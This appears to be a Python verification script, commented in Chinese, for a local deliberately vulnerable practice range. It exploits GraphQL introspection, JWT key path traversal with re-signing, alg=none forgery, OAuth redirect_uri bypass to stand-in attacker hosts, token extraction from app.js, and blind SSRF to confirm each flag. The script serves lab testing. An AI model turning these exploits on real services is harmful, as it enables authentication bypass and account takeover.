#!/usr/bin/env python3
"""AIAS L1 变体靶场 — 首杀验证（L4 证据脚本）。

对已启动的 `aias-lab-l1`（默认 http://127.0.0.1:18100）用 httpx 真打一遍，
每个变体 5 项，全部走“漏洞路径”拿 flag（不是只读 /flag）：

  graphql：introspection(a) / __type 提示(b) → 隐藏字段 flag_graphql
  jwt    ：kid 目录遍历读密钥后重签(a) / alg=none 伪造(b) → /jwt/admin
  oauth  ：前缀匹配绕过(a) / 完全开放(b) → 302 Location 里的 code
  js     ：/app.js 提取隐藏 API 与候选 token → /api/v1/internal/debug
  ssrf   ：盲 SSRF 只回 {"ok":true,"fetched":true}，用 /_lab/ssrf_hits 证明服务端真发了请求

用法：
  python scripts/labs/verify_lab_l1.py
  python scripts/labs/verify_lab_l1.py --base http://127.0.0.1:18100
  python scripts/labs/verify_lab_l1.py --start        # 健康检查失败时自动 docker compose up -d

退出码：0 = 10/10 PASS；1 = 有 FAIL / 靶场不可达。
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import re
import subprocess
import sys
import time
import urllib.parse
from typing import Any, Callable

import httpx

# Windows 控制台/管道默认 CP936，中文会乱码；统一按 UTF-8 输出（便于证据落盘）。
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")  # type: ignore[attr-defined]
    except (AttributeError, ValueError):
        pass

DEFAULT_BASE = os.getenv("LAB_L1_BASE", "http://127.0.0.1:18100")
VARIANTS = ("a", "b")
ITEMS = ("graphql", "jwt", "oauth", "js", "ssrf")
LAB_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "labs", "L1"))
COMPOSE_FILE = "docker-compose.lab-l1.yml"


# ------------------------------------------------------------------ 编码工具
def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64u_dec(text: str) -> bytes:
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def forge_hs256(header: dict[str, Any], payload: dict[str, Any], key: str) -> str:
    h = b64u(json.dumps(header, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(key.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{b64u(sig)}"


def forge_none(payload: dict[str, Any]) -> str:
    h = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


def decode_header(token: str) -> dict[str, Any]:
    return json.loads(b64u_dec(token.split(".")[0]))


def flag_of(client: httpx.Client, base: str, name: str) -> str:
    r = client.get(f"{base}/flag/{name}")
    r.raise_for_status()
    return str(r.json()["flag"])


# -------------------------------------------------------------------- 断言项
def check_graphql(client: httpx.Client, base: str, variant: str) -> tuple[bool, str]:
    expected = flag_of(client, base, "graphql")
    if variant == "a":
        q = (
            "query { __schema { queryType { name } types { name kind "
            "fields { name description } } } }"
        )
        r = client.post(f"{base}/graphql", params={"variant": "a"}, json={"query": q})
        if r.status_code != 200:
            return False, f"introspection HTTP {r.status_code}: {r.text[:180]}"
        if "flag_graphql" not in r.text:
            return False, "introspection 没有暴露隐藏字段 flag_graphql"
        r2 = client.post(
            f"{base}/graphql", params={"variant": "a"}, json={"query": "{ flag_graphql }"}
        )
        flag = ((r2.json().get("data") or {}) if r2.status_code == 200 else {}).get("flag_graphql")
        if flag != expected:
            return False, f"隐藏字段取值失败: HTTP {r2.status_code} {r2.text[:180]}"
        return True, f"introspection 暴露 flag_graphql → {flag}"

    # variant=b：__schema 关闭，但 __type 仍可枚举字段名
    r = client.post(
        f"{base}/graphql",
        params={"variant": "b"},
        json={"query": "query { __schema { queryType { name } } }"},
    )
    if "introspection disabled" not in r.text:
        return False, f"b 变体 introspection 未按预期关闭: HTTP {r.status_code} {r.text[:180]}"
    r2 = client.post(
        f"{base}/graphql",
        params={"variant": "b"},
        json={"query": 'query { __type(name: "Query") { fields { name } } }'},
    )
    fields = (((r2.json().get("data") or {}).get("__type") or {}).get("fields") or []) if r2.status_code == 200 else []
    names = [f.get("name") for f in fields]
    if "flag_graphql" not in names:
        return False, f"__type 未暴露隐藏字段: {names}"
    r3 = client.post(
        f"{base}/graphql", params={"variant": "b"}, json={"query": "{ flag_graphql }"}
    )
    flag = ((r3.json().get("data") or {}) if r3.status_code == 200 else {}).get("flag_graphql")
    if flag != expected:
        return False, f"经 __type 提示后取值失败: HTTP {r3.status_code} {r3.text[:180]}"
    return True, f"introspection disabled + __type 提示 → {flag}"


def _login(client: httpx.Client, base: str, variant: str) -> tuple[str, dict[str, Any]]:
    r = client.post(f"{base}/jwt/login", params={"variant": variant})
    r.raise_for_status()
    token = str(r.json()["token"])
    return token, decode_header(token)


def check_jwt(client: httpx.Client, base: str, variant: str) -> tuple[bool, str]:
    expected = flag_of(client, base, "jwt")
    token, header = _login(client, base, variant)
    now = int(time.time())

    # 负向对照：登录发的低权 token 不能直接进 admin
    r_low = client.get(
        f"{base}/jwt/admin", params={"variant": variant},
        headers={"Authorization": f"Bearer {token}"},
    )
    if r_low.status_code == 200:
        return False, "低权登录 token 直接拿到 flag（靶点失效）"

    if variant == "a":
        kid = header.get("kid")
        if kid != "../../jwks/../secret":
            return False, f"kid 不是契约值: {kid!r}"
        # %2e%2e 是为了让客户端不做 dot-segment 归一化；服务端 unquote 后即 ..
        r = client.get(
            base + "/jwks/%2e%2e/%2e%2e/jwks/%2e%2e/secret", params={"variant": "a"}
        )
        if r.status_code != 200 or not r.text.strip():
            return False, f"kid 目录遍历读密钥失败: HTTP {r.status_code} {r.text[:120]!r}"
        secret = r.text.strip()
        forged = forge_hs256(
            {"alg": "HS256", "typ": "JWT", "kid": kid},
            {"sub": "admin", "role": "admin", "iss": "aias-lab-l1", "exp": now + 600},
            secret,
        )
        r2 = client.get(
            f"{base}/jwt/admin", params={"variant": "a"},
            headers={"Authorization": f"Bearer {forged}"},
        )
        if r2.status_code != 200:
            return False, f"用泄露密钥重签后仍 401: {r2.text[:180]}"
        got = r2.json().get("flag")
        if got != expected:
            return False, f"flag 不一致: {got} != {expected}"
        # a 变体必须拒绝 alg=none
        none_tok = forge_none({"sub": "admin", "role": "admin", "exp": now + 600})
        r_none = client.get(
            f"{base}/jwt/admin", params={"variant": "a"},
            headers={"Authorization": f"Bearer {none_tok}"},
        )
        if r_none.status_code == 200:
            return False, "a 变体错误地接受了 alg=none"
        return True, f"kid 遍历读到 {len(secret)} 字节密钥 → 重签 HS256 → {got}"

    # variant=b：alg=none
    r_jwks = client.get(
        base + "/jwks/%2e%2e/%2e%2e/jwks/%2e%2e/secret", params={"variant": "b"}
    )
    if r_jwks.status_code != 403:
        return False, f"b 变体未拦截 kid 遍历: HTTP {r_jwks.status_code}"
    none_tok = forge_none(
        {"sub": "admin", "role": "admin", "iss": "aias-lab-l1", "exp": now + 600}
    )
    r2 = client.get(
        f"{base}/jwt/admin", params={"variant": "b"},
        headers={"Authorization": f"Bearer {none_tok}"},
    )
    if r2.status_code != 200:
        return False, f"alg=none 未通过: HTTP {r2.status_code} {r2.text[:180]}"
    got = r2.json().get("flag")
    if got != expected:
        return False, f"flag 不一致: {got} != {expected}"
    return True, f"alg=none 伪造 role=admin → {got}"


def check_oauth(client: httpx.Client, base: str, variant: str) -> tuple[bool, str]:
    expected = flag_of(client, base, "oauth")
    if variant == "a":
        r_bad = client.get(
            f"{base}/oauth/authorize",
            params={
                "variant": "a", "client_id": "lab-web",
                "redirect_uri": "https://evil.example/steal", "state": "xyz",
                "response_type": "code",
            },
        )
        if r_bad.status_code != 400:
            return False, f"未注册回调应 400，实际 HTTP {r_bad.status_code}"
        target = "https://lab.evil.test/steal"
        r = client.get(
            f"{base}/oauth/authorize",
            params={
                "variant": "a", "client_id": "lab-web",
                "redirect_uri": target, "state": "xyz", "response_type": "code",
            },
        )
        if r.status_code != 302:
            return False, f"前缀绕过未 302: HTTP {r.status_code} {r.text[:180]}"
        loc = r.headers.get("location", "")
        q = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(loc).query))
        code = q.get("code", "")
        if code != expected:
            return False, f"Location 里 code 不对: {loc[:180]}"
        r2 = client.get(
            f"{base}/oauth/callback", params={"variant": "a", "code": code, "state": q.get("state", "")}
        )
        if (r2.json() or {}).get("code") != code:
            return False, f"/oauth/callback 未回显 code: {r2.text[:180]}"
        return True, f"startswith 前缀绕过 → 302 {loc}"

    # variant=b：完全不校验
    r = client.get(
        f"{base}/oauth/authorize",
        params={
            "variant": "b", "client_id": "lab-web",
            "redirect_uri": "https://attacker.example/steal", "state": "xyz",
            "response_type": "code",
        },
    )
    if r.status_code != 302:
        return False, f"b 变体未开放重定向: HTTP {r.status_code} {r.text[:180]}"
    loc = r.headers.get("location", "")
    q = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(loc).query))
    code = q.get("code", "")
    if code != expected:
        return False, f"Location 里 code 不对: {loc[:180]}"
    if q.get("state") != "xyz":
        return False, f"state 未透传: {loc[:180]}"
    r2 = client.get(f"{base}/oauth/callback", params={"variant": "b", "code": code})
    if (r2.json() or {}).get("code") != code:
        return False, f"/oauth/callback 未回显 code: {r2.text[:180]}"
    return True, f"任意 redirect_uri → 302 {loc}"


def check_js(client: httpx.Client, base: str, variant: str) -> tuple[bool, str]:
    expected = flag_of(client, base, "js")
    r = client.get(f"{base}/app.js", params={"variant": variant})
    if r.status_code != 200:
        return False, f"/app.js HTTP {r.status_code}"
    js = r.text
    if "/api/v1/internal/debug" not in js:
        return False, "/app.js 里没有隐藏 API 路径"
    candidates = list(dict.fromkeys(re.findall(r"sk-lab-[0-9a-f]{6,32}", js)))
    if not candidates:
        return False, "/app.js 里没有 sk-lab-* 候选 token"
    used, flag = "", ""
    for token in candidates:
        rr = client.get(
            f"{base}/api/v1/internal/debug", params={"variant": variant},
            headers={"X-Lab-Token": token},
        )
        if rr.status_code == 200:
            used, flag = token, str((rr.json() or {}).get("flag", ""))
            break
    if not used:
        return False, f"{len(candidates)} 个候选 token 全部无效"
    if flag != expected:
        return False, f"flag 不一致: {flag} != {expected}"
    r_no = client.get(f"{base}/api/v1/internal/debug", params={"variant": variant})
    if r_no.status_code != 401:
        return False, f"无 token 应 401，实际 HTTP {r_no.status_code}"
    return True, f"从 app.js 提取 {len(candidates)} 个候选，命中 {used} → {flag}"


def check_ssrf(client: httpx.Client, base: str, variant: str) -> tuple[bool, str]:
    before = client.get(f"{base}/_lab/ssrf_hits").json().get("count", 0)
    url = "http://127.0.0.1:18100/healthz"
    r = client.get(f"{base}/ssrf", params={"variant": variant, "url": url})
    if r.status_code != 200:
        return False, f"/ssrf HTTP {r.status_code}"
    body = r.json()
    if body != {"ok": True, "fetched": True}:
        return False, f"盲 SSRF 回包不符合契约: {body}"
    after = client.get(f"{base}/_lab/ssrf_hits").json()
    hits = after.get("hits") or []
    if after.get("count", 0) <= before:
        return False, "服务端没有真的发出请求（回连探针没增长）"
    last = hits[-1] if hits else {}
    if not last.get("ok"):
        return False, f"服务端请求失败: {last.get('error')}"
    if url not in (last.get("url") or ""):
        return False, f"回连记录 url 不匹配: {last.get('url')}"
    return True, f"盲回包 {body}；服务端回连 {url} → status={last.get('status')}"


CHECKS: list[tuple[str, Callable[[httpx.Client, str, str], tuple[bool, str]]]] = [
    ("graphql", check_graphql),
    ("jwt", check_jwt),
    ("oauth", check_oauth),
    ("js", check_js),
    ("ssrf", check_ssrf),
]


# ---------------------------------------------------------------------- 启动
def try_start_container() -> None:
    print(f"[lab] 尝试启动靶场: docker compose -f {COMPOSE_FILE} up -d --build", flush=True)
    try:
        subprocess.run(
            ["docker", "compose", "-f", COMPOSE_FILE, "up", "-d", "--build"],
            cwd=LAB_DIR, check=False, timeout=600,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        print(f"[lab] 启动命令失败: {exc}", flush=True)


def wait_healthy(client: httpx.Client, base: str, timeout: float) -> dict[str, Any] | None:
    deadline = time.time() + timeout
    last = ""
    while time.time() < deadline:
        try:
            r = client.get(f"{base}/healthz")
            if r.status_code == 200 and r.json().get("status") == "ok":
                return r.json()
            last = f"HTTP {r.status_code}"
        except Exception as exc:
            last = f"{type(exc).__name__}"
        time.sleep(1.0)
    print(f"[lab] 健康检查超时（{timeout:.0f}s），最后一次: {last}", flush=True)
    return None


def main() -> int:
    parser = argparse.ArgumentParser(description="AIAS L1 变体靶场首杀验证")
    parser.add_argument("--base", default=DEFAULT_BASE, help=f"靶场地址（默认 {DEFAULT_BASE}）")
    parser.add_argument("--timeout", type=float, default=15.0, help="单请求超时秒数")
    parser.add_argument("--wait", type=float, default=45.0, help="等待 healthy 秒数")
    parser.add_argument("--start", action="store_true", help="健康检查失败时尝试 docker compose up -d --build")
    args = parser.parse_args()

    base = args.base.rstrip("/")
    print("== AIAS L1 变体靶场 — 首杀验证（L4） ==")
    print(f"base = {base}")

    with httpx.Client(timeout=args.timeout, follow_redirects=False) as client:
        health = wait_healthy(client, base, args.wait)
        if health is None and args.start:
            try_start_container()
            health = wait_healthy(client, base, 180.0)
        if health is None:
            print("FAIL  靶场不可达：先跑 scripts/labs/start_lab_l1.ps1 或 docker compose up -d")
            return 1

        if health.get("variants") != list(VARIANTS):
            print(f"FAIL  /healthz variants 异常: {health}")
            return 1
        print(f"healthz = {json.dumps(health, ensure_ascii=False)}")

        per_variant: dict[str, list[tuple[str, bool, str]]] = {}
        for variant in VARIANTS:
            print(f"\n[variant={variant}]")
            rows: list[tuple[str, bool, str]] = []
            for item, fn in CHECKS:
                try:
                    ok, detail = fn(client, base, variant)
                except Exception as exc:  # 任何异常都记 FAIL，不中断整轮
                    ok, detail = False, f"{type(exc).__name__}: {exc}"
                rows.append((item, ok, detail))
                print(f"  [{'PASS' if ok else 'FAIL'}] {item:<8} {detail}")
            hits = sum(1 for _, ok, _ in rows if ok)
            per_variant[variant] = rows
            print(f"  首杀率 variant={variant}: {hits}/{len(rows)} ({hits * 100 // len(rows)}%)")

        total = sum(len(v) for v in per_variant.values())
        passed = sum(1 for rows in per_variant.values() for _, ok, _ in rows if ok)
        print("\n== 汇总 ==")
        for variant in VARIANTS:
            rows = per_variant[variant]
            hits = sum(1 for _, ok, _ in rows if ok)
            print(f"  变体 {variant} 首杀率: {hits}/{len(rows)}")
        print(f"  总通过: {passed}/{total}")
        if passed == total:
            print("RESULT PASS  10/10（a=5/5, b=5/5）")
            return 0
        failed = [f"{v}:{item}" for v, rows in per_variant.items() for item, ok, _ in rows if not ok]
        print(f"RESULT FAIL  失败项: {', '.join(failed)}")
        return 1


if __name__ == "__main__":
    sys.exit(main())
